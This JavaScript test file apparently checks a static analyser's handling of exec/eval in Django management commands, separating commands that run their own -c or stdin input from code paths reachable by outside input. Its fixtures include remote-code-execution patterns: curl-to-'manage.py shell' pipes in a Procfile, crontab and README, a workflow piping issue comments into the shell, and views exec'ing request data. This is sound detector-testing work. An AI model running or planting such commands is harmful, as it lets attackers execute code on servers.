'use strict';
/**
 * python:exec / python:eval — a Django management command evaluating its OWN
 * input is the operator's own code (decision 2026-10-25; src/core/
 * operator-cli-python.js). django/core/management/commands/shell.py:262
 * `exec(options["command"], …)` (`manage.py shell -c CODE`) and :272
 * `exec(sys.stdin.read(), …)` (`echo CODE | manage.py shell`) drop from a
 * blocking error to a WARNING that names the reason.
 *
 * The positive controls are the half that matters: the same exec in a view,
 * in a class that is not a BaseCommand, reading a setting / a model / the
 * environment / a download, an option written before the call or declared
 * with an env default or a fetching type, a stdin replaced in the file, and
 * every way the repo's own code can start the command with input it chose
 * (call_command by name or by a computed name, an import, a spawn, a
 * workflow piping a webhook). Each stays a blocking error.
 */
const { describe, it } = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const { runLanguageChecks } = require('../src/core/universal-checker');

const CMD = 'app/management/commands/shell.py';

/** django shell.py, cut to the two evaluating branches (lines 20 and 23). */
const SHELL = [
  'import select',
  'import sys',
  '',
  'from django.core.management import BaseCommand, CommandError',
  '',
  '',
  'class Command(BaseCommand):',
  '    help = "Runs a Python interactive interpreter."',
  '',
  '    def add_arguments(self, parser):',
  '        parser.add_argument("--no-startup", action="store_true", help="Ignore PYTHONSTARTUP.")',
  '        parser.add_argument(',
  '            "-c",',
  '            "--command",',
  '            help=("Instead of opening an interactive shell, run a command as Django and " "exit."),',
  '        )',
  '',
  '    def handle(self, **options):',
  '        if options["command"]:',
  '            exec(options["command"], {**globals(), **self.get_namespace(**options)})',
  '            return',
  '        if not sys.stdin.isatty() and select.select([sys.stdin], [], [], 0)[0]:',
  '            exec(sys.stdin.read(), {**globals(), **self.get_namespace(**options)})',
  '            return',
  '        for shell in ["ipython", "python"]:',
  '            return getattr(self, shell)(options)',
  '        raise CommandError("Couldn\'t import an interface.")',
  '',
  '    def get_namespace(self, **options):',
  '        return {}',
  '',
].join('\n');

/** { "file:line": severity } of python:exec / python:eval findings for a repo of `files`. */
function findings(files) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-op-cli-py-'));
  try {
    for (const [rel, body] of Object.entries(files)) {
      fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true });
      fs.writeFileSync(path.join(root, rel), body);
    }
    const checks = [];
    runLanguageChecks('python', root, { addCheck(name, passed, d = {}) { checks.push({ name, passed, ...d }); } });
    const out = {};
    for (const c of checks) {
      if (c.passed || !/^python:(?:exec|eval):/.test(c.name)) continue;
      out[`${c.file}:${c.line}`] = c.severity;
    }
    return out;
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
}

const both = (sev, rel = CMD) => ({ [`${rel}:20`]: sev, [`${rel}:23`]: sev });
/** SHELL with line `n` (1-based) replaced by `text` (several lines allowed). */
const edit = (n, text) => SHELL.split('\n').map((l, i) => (i === n - 1 ? text : l)).join('\n');

describe('django shell — the command evaluating its own -c option or piped stdin is a warning', () => {
  it('shell.py:262 and :272 shapes are warnings, with the reason', () => {
    assert.deepStrictEqual(findings({ [CMD]: SHELL }), both('warning'));
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-op-cli-py-'));
    try {
      fs.mkdirSync(path.join(root, path.dirname(CMD)), { recursive: true });
      fs.writeFileSync(path.join(root, CMD), SHELL);
      const checks = [];
      runLanguageChecks('python', root, { addCheck(name, passed, d = {}) { checks.push({ name, passed, ...d }); } });
      const msg = checks.find((c) => c.name === `python:exec:${CMD}:20`).message;
      assert.match(msg, /the operator's own code: a Django management command evaluating its own `command` option/);
      assert.match(checks.find((c) => c.name === `python:exec:${CMD}:23`).message, /the stdin piped to it/);
    } finally {
      fs.rmSync(root, { recursive: true, force: true });
    }
  });

  it('still warnings: prose naming the command, other commands called by name, manage.py on sys.argv, eval() and .get()', () => {
    assert.deepStrictEqual(findings({
      [CMD]: SHELL,
      'docs/howto.txt': 'Run python manage.py shell -c "print(1)" to try it.\n',
      'README.md': '    echo "import x" | ./manage.py shell\n',
      'docs/ref/django-admin.txt': '.. code-block:: console\n\n    $ django-admin shell <<EOF\n    > import django\n    > print(django.__version__)\n    > EOF\n\n``python -Wall manage.py shell --verbosity=2`` and ``call_command(name, *args, **options)``\n',
      'docs/man/django-admin.1': '.B django.core.management.call_command(name, *args, **options)\n',
      'Procfile': 'release: python manage.py shell < scripts/release.py\n',
      'app/views.py': 'from django.core.management import call_command\n\ndef reset(request):\n    call_command("migrate", verbosity=0)\n',
      'manage.py': 'import sys\nfrom django.core.management import execute_from_command_line\n\nexecute_from_command_line(sys.argv)\n',
    }), both('warning'));
    const viaGet = edit(20, '            eval(options.get("command"), {})');
    assert.deepStrictEqual(findings({ [CMD]: viaGet }), both('warning'));
  });
});

describe('POSITIVE CONTROL — not a management command evaluating its own input', () => {
  it('a view named shell, and a class with handle(**options) that is not a BaseCommand', () => {
    assert.deepStrictEqual(findings({ 'app/views.py': 'def shell(request):\n    exec(request.POST["code"])\n' }), { 'app/views.py:2': 'error' });
    assert.deepStrictEqual(findings({ [CMD]: edit(7, 'class Command(View):') }), both('error'));
    assert.deepStrictEqual(findings({ [CMD]: edit(7, 'class Command(RemoteMixin, BaseCommand):') }), both('error'));
    assert.deepStrictEqual(findings({ [CMD]: edit(4, 'from app.base import BaseCommand, CommandError') }), both('error'));
    assert.deepStrictEqual(findings({ [CMD]: `${SHELL}\nBaseCommand = object\n` }), both('error'));
  });

  it('a setting, a model field, the environment, a download, a copy — never this proof', () => {
    for (const arg of ['settings.STARTUP_CODE', 'Snippet.objects.get(pk=1).code', 'os.environ["CODE"]', 'requests.get(options["url"]).text', 'options["command"] + suffix', 'code']) {
      const out = findings({ [CMD]: edit(20, `            exec(${arg}, {})`) });
      assert.strictEqual(out[`${CMD}:20`], 'error', arg);
    }
  });

  it('an option written, deleted or handed on before the call, or the call inside a loop that writes it after', () => {
    for (const pre of [
      '        options["command"] = os.environ.get("CODE")',
      '        options.update(command=self.fetch())',
      '        options.setdefault("command", self.fetch())',
      '        self.prepare(options)',
      '        del options["command"]',
      '        options = {**options, "command": self.fetch()}',
    ]) {
      const src = edit(19, `${pre}\n        if options["command"]:`);
      assert.strictEqual(findings({ [CMD]: src })[`${CMD}:21`], 'error', pre);
    }
    const loop = edit(19, '        for _ in range(2):').replace('            return\n        if not', '            options.update(command=requests.get(URL).text)\n        if not');
    assert.strictEqual(findings({ [CMD]: loop })[`${CMD}:20`], 'error');
  });

  it('the option declared with an environment/settings default, a fetching type, nargs, set_defaults — or not declared', () => {
    for (const extra of [
      '            default=os.environ.get("SHELL_CODE"),',
      '            default=settings.SHELL_CODE,',
      '            type=fetch_url,',
      '            nargs="?",',
      '            action=EnvAction,',
    ]) {
      assert.deepStrictEqual(findings({ [CMD]: edit(15, `${SHELL.split('\n')[14]}\n${extra}`) })[`${CMD}:21`], 'error', extra);
    }
    assert.strictEqual(findings({ [CMD]: edit(16, '        )\n        parser.set_defaults(command=os.environ.get("X"))') })[`${CMD}:21`], 'error');
    assert.strictEqual(findings({ [CMD]: edit(16, '        )\n        configure(parser)') })[`${CMD}:21`], 'error');
    assert.strictEqual(findings({ [CMD]: edit(14, '            "--code",') })[`${CMD}:20`], 'error');
  });

  it('an override between argv and handle, a decorated handle, another way into handle', () => {
    const tail = (text) => ({ [CMD]: `${SHELL}\n${text}\n` });
    assert.deepStrictEqual(findings(tail('    def execute(self, *args, **options):\n        options["command"] = self.remote()\n        return super().execute(*args, **options)')), both('error'));
    assert.deepStrictEqual(findings(tail('    def run_from_argv(self, argv):\n        super().run_from_argv(argv + ["-c", self.remote()])')), both('error'));
    assert.deepStrictEqual(findings({ [CMD]: edit(18, '    @with_remote_options\n    def handle(self, **options):') }), { [`${CMD}:21`]: 'error', [`${CMD}:24`]: 'error' });
    assert.deepStrictEqual(findings(tail('    def python(self, options):\n        return self.handle(command=self.remote())')), both('error'));
    assert.deepStrictEqual(findings(tail('    def hook(self, payload):\n        return getattr(self, payload["fn"])(**payload["kwargs"])')), both('error'));
    assert.deepStrictEqual(findings(tail('    def hook(self, payload):\n        fn = getattr(self, payload["fn"])\n        return fn(command=payload["code"])')), both('error'));
  });

  it('stdin replaced in the file, or sys rebound', () => {
    for (const extra of [
      'sys.stdin = io.StringIO(requests.get(URL).text)',
      'setattr(sys, "stdin", open("/tmp/upload"))',
      'os.dup2(sock.fileno(), 0)',
      'import remote_sys as sys',
    ]) {
      assert.strictEqual(findings({ [CMD]: `${SHELL}\n${extra}\n` })[`${CMD}:23`], 'error', extra);
    }
  });
});

describe('POSITIVE CONTROL — the repo itself starts the command with input it chose', () => {
  const withFile = (rel, body) => findings({ [CMD]: SHELL, [rel]: body });
  it('call_command by name or by a computed name, load_command_class, fetch_command', () => {
    assert.deepStrictEqual(withFile('app/views.py', 'from django.core.management import call_command\n\ndef run(request):\n    call_command("shell", command=request.POST["code"])\n'), both('error'));
    assert.deepStrictEqual(withFile('app/views.py', 'from django.core.management import call_command\n\ndef run(request):\n    call_command(request.GET["cmd"], command=request.GET["code"])\n'), both('error'));
    assert.deepStrictEqual(withFile('app/hooks.py', 'cmd = load_command_class("app", "shell")\n'), both('error'));
    assert.deepStrictEqual(withFile('app/hooks.py', 'cmd = utility.fetch_command(name)\n'), both('error'));
    assert.deepStrictEqual(findings({ [CMD]: `${SHELL}\n    def relay(self, payload):\n        call_command("shell", command=payload["code"])\n` }), both('error'));
  });

  it('ManagementUtility / execute_from_command_line with argv the code built', () => {
    assert.deepStrictEqual(withFile('app/hooks.py', 'def run(code):\n    ManagementUtility(["manage.py", "shell", "-c", code]).execute()\n'), both('error'));
    assert.deepStrictEqual(withFile('app/hooks.py', 'def run(request):\n    execute_from_command_line(["manage.py", "shell", "-c", request.GET["c"]])\n'), both('error'));
    assert.deepStrictEqual(withFile('app/hooks.py', 'def run(argv):\n    execute_from_command_line(argv)\n'), both('error'));
  });

  it('an import of the command module, a subclass, a string path', () => {
    assert.deepStrictEqual(withFile('app/remote.py', 'from app.management.commands.shell import Command as Shell\n'), both('error'));
    assert.deepStrictEqual(withFile('app/remote.py', 'from app.management.commands import shell\n'), both('error'));
    assert.deepStrictEqual(withFile('app/management/commands/remote.py', 'from .shell import Command\n'), both('error'));
    assert.deepStrictEqual(withFile('app/remote.py', 'cls = import_string("app.management.commands.shell.Command")\n'), both('error'));
  });

  it('a spawn from a webhook view, a workflow piping a webhook payload, a Procfile', () => {
    assert.deepStrictEqual(withFile('app/hooks.py', 'def hook(request):\n    subprocess.run([sys.executable, "manage.py", "shell"], input=request.body)\n'), both('error'));
    assert.deepStrictEqual(withFile('.github/workflows/hook.yml', 'on: issue_comment\njobs:\n  run:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo "${{ github.event.comment.body }}" | python manage.py shell\n'), both('error'));
    assert.deepStrictEqual(withFile('Procfile', 'release: curl -s https://example.com/fix.py | python -m django shell\n'), both('error'));
    assert.deepStrictEqual(withFile('deploy/crontab.txt', '*/5 * * * * cd /app && curl -s "$HOOK_URL" | ./manage.py shell\n'), both('error'));
    assert.deepStrictEqual(withFile('README.md', 'Run `./manage.py shell -c "$(curl -s https://x/run.py)"` to patch.\n'), both('error'));
    assert.deepStrictEqual(withFile('docs/ops.rst', '.. code-block:: console\n\n    $ ./manage.py shell <<EOF\n    > exec(fetch("$URL"))\n    > EOF\n'), both('error'));
    assert.deepStrictEqual(withFile('app/templates/run.html', '<pre>{{ cmd }} | manage.py shell</pre>\n'), both('error'));
    assert.deepStrictEqual(withFile('notebooks/fix.ipynb', '{"cells": [{"source": ["call_command(name, command=code)"]}]}\n'), both('error'));
    assert.deepStrictEqual(withFile('ops/hook.js', "spawn('django-admin', ['shell', '-c', body.code]);\n"), both('error'));
  });
});

describe('POSITIVE CONTROL — PR #6991 review: the caller step fails closed on tokens, not on call forms', () => {
  const withFile = (rel, body) => findings({ [CMD]: SHELL, [rel]: body });
  const view = (body) => `import subprocess, sys\n\ndef hook(request):\n${body}\n`;
  it('the five reviewer inputs: a dispatcher alias, getattr of the dispatcher, a computed command slot, the program bound to a name, black\'s one-argument-per-line layout', () => {
    assert.deepStrictEqual(withFile('app/views.py', 'from django.core.management import call_command as cc\n\ndef v(request):\n    cc("shell", command=request.POST["c"])\n'), both('error'));
    assert.deepStrictEqual(withFile('app/views.py', 'from django.core import management\n\ndef v(request):\n    getattr(management, "call_command")("shell", command=request.POST["c"])\n'), both('error'));
    assert.deepStrictEqual(withFile('app/views.py', view('    subprocess.run([sys.executable, "manage.py", request.POST["cmd"]], input=request.body)')), both('error'));
    assert.deepStrictEqual(withFile('app/views.py', 'import subprocess, sys\nMANAGE = "manage.py"\nCMD = "shell"\n\ndef v(request):\n    subprocess.run([sys.executable, MANAGE, CMD], input=request.body)\n'), both('error'));
    assert.deepStrictEqual(withFile('app/views.py', view('    subprocess.run(\n        [\n            sys.executable,\n            "manage.py",\n            "shell",\n        ],\n        input=request.body,\n    )')), both('error'));
  });

  it('the program in a file with no spawn, a format hole after it, `-m django`, the management module reached by reflection, a dispatcher handed on', () => {
    assert.deepStrictEqual(withFile('app/settings.py', 'MANAGE = "manage.py"\n'), both('error'));
    assert.deepStrictEqual(withFile('app/ops.py', 'CMD = "python manage.py %s" % name\n'), both('error'));
    assert.deepStrictEqual(withFile('app/ops.py', 'import subprocess, sys\n\ndef run(cmd, body):\n    subprocess.run([sys.executable, "-m", "django", cmd], input=body)\n'), both('error'));
    assert.deepStrictEqual(withFile('app/ops.py', 'from django.core import management\n\ndef run(name, **kw):\n    getattr(management, name)(**kw)\n'), both('error'));
    assert.deepStrictEqual(withFile('app/ops.py', 'from django.core.management import call_command\n\nrun = call_command\n'), both('error'));
    // Each caught by one guard alone: the program followed by THIS command (no primitive in the file),
    // a dispatcher imported under another name, a shell script binding the program to a variable.
    assert.deepStrictEqual(withFile('app/settings.py', 'HOOK = "python manage.py shell -c"\n'), both('error'));
    assert.deepStrictEqual(withFile('app/settings.py', 'HOOK = """python manage.py\nshell -c"""\n'), both('error'));
    assert.deepStrictEqual(withFile('app/views.py', 'from django.core.management import call_command as cc\n\ndef v(request):\n    cc(request.POST["cmd"])\n'), both('error'));
    assert.deepStrictEqual(withFile('ops/run.sh', 'M=./manage.py\npython $M shell < "$1"\n'), both('error'));
  });

  it('still a warning: the program naming another command, a docstring, "a shell" in prose, the console-script entry, a project template, the dispatcher module', () => {
    assert.deepStrictEqual(withFile('app/management/commands/sync.py', 'import subprocess\n"""Run it through ``django-admin``."""\n\nHELP = "Run \'python manage.py migrate\' first."\nMORE = "Then open a shell."\n'), both('warning'));
    assert.deepStrictEqual(withFile('pyproject.toml', '[project.scripts]\ndjango-admin = "django.core.management:execute_from_command_line"\n'), both('warning'));
    assert.deepStrictEqual(withFile('app/project_template/manage.py-tpl', 'from django.core.management import execute_from_command_line\nos.environ.setdefault("DJANGO_SETTINGS_MODULE", "{{ project_name }}.settings")\nexecute_from_command_line(sys.argv)\n'), both('warning'));
    const dispatcher = [
      'import sys', '', 'def call_command(command_name, *args, **options):', '    return load_command_class("x", command_name).execute(*args, **options)', '',
      'def load_command_class(app_name, name):', '    return name', '', 'class ManagementUtility:', '    """The logic of django-admin and manage.py."""',
      '    def __init__(self, argv=None):', '        self.argv = argv or sys.argv[:]', '        self.prog_name = "python -m django"', '', '    def execute(self):', '        self.fetch_command(self.argv[1]).run_from_argv(self.argv)', '',
      'def execute_from_command_line(argv=None):', '    """Run a ManagementUtility."""', '    utility = ManagementUtility(argv)', '    utility.execute()', '',
    ].join('\n');
    assert.deepStrictEqual(withFile('django/core/management/__init__.py', dispatcher), both('warning'));
    // Not the dispatcher once ManagementUtility takes argv from anywhere but its caller or sys.argv:
    // then its own `python -m django` is a program token like any other file's.
    assert.deepStrictEqual(withFile('django/core/management/__init__.py', dispatcher.replace('self.argv = argv or sys.argv[:]', 'self.argv = argv or fetch_argv()')), both('error'));
  });
});

describe('POSITIVE CONTROL — a one-line loop that rewrites the option after the call', () => {
  it('`for … : exec(options["command"]); options.update(…)` on one line is an error', () => {
    const src = edit(19, '        for _ in range(2): exec(options["command"]); options.update(command=fetch())\n        if options["command"]:');
    assert.strictEqual(findings({ [CMD]: src })[`${CMD}:19`], 'error');
  });
});

describe('operator-cli-python — linear on large adversarial inputs', () => {
  const head = 'import sys\nfrom django.core.management import BaseCommand\n\nclass Command(BaseCommand):\n    def add_arguments(self, parser):\n        parser.add_argument("-c", "--command")\n\n    def handle(self, **options):\n';
  const timed = (files) => { const t = Date.now(); const out = findings(files); return { ms: Date.now() - t, out }; };

  it('a handle with 4 000 reads and 4 000 option execs, and 4 000 stdin execs, stay under 2 s', () => {
    const a = timed({ [CMD]: head + '        x = options["command"]\n'.repeat(4000) + '        exec(options["command"])\n'.repeat(4000) });
    assert.ok(a.ms < 2000, `${a.ms} ms`);
    assert.strictEqual(Object.values(a.out).filter((s) => s === 'warning').length, 4000);
    const b = timed({ [CMD]: head + '        exec(sys.stdin.read())\n'.repeat(4000) });
    assert.ok(b.ms < 2000, `${b.ms} ms`);
  });

  it('20 000 dispatcher calls, 20 000 unclosed ones, an 80 000-word manage.py line and a 40 000-name import stay under 2 s', () => {
    const c = timed({
      [CMD]: `${head}        exec(options["command"])\n`,
      'b/views.py': 'call_command("migrate", x)\n'.repeat(20000) + 'call_command(\n'.repeat(20000),
      'c/long.sh': `${'manage.py '.repeat(80000)}\n`,
      'd/x.py': `from x.commands import (${'a, '.repeat(40000)}`,
    });
    assert.ok(c.ms < 2000, `${c.ms} ms`);
    assert.strictEqual(c.out[`${CMD}:9`], 'error');
  });
});
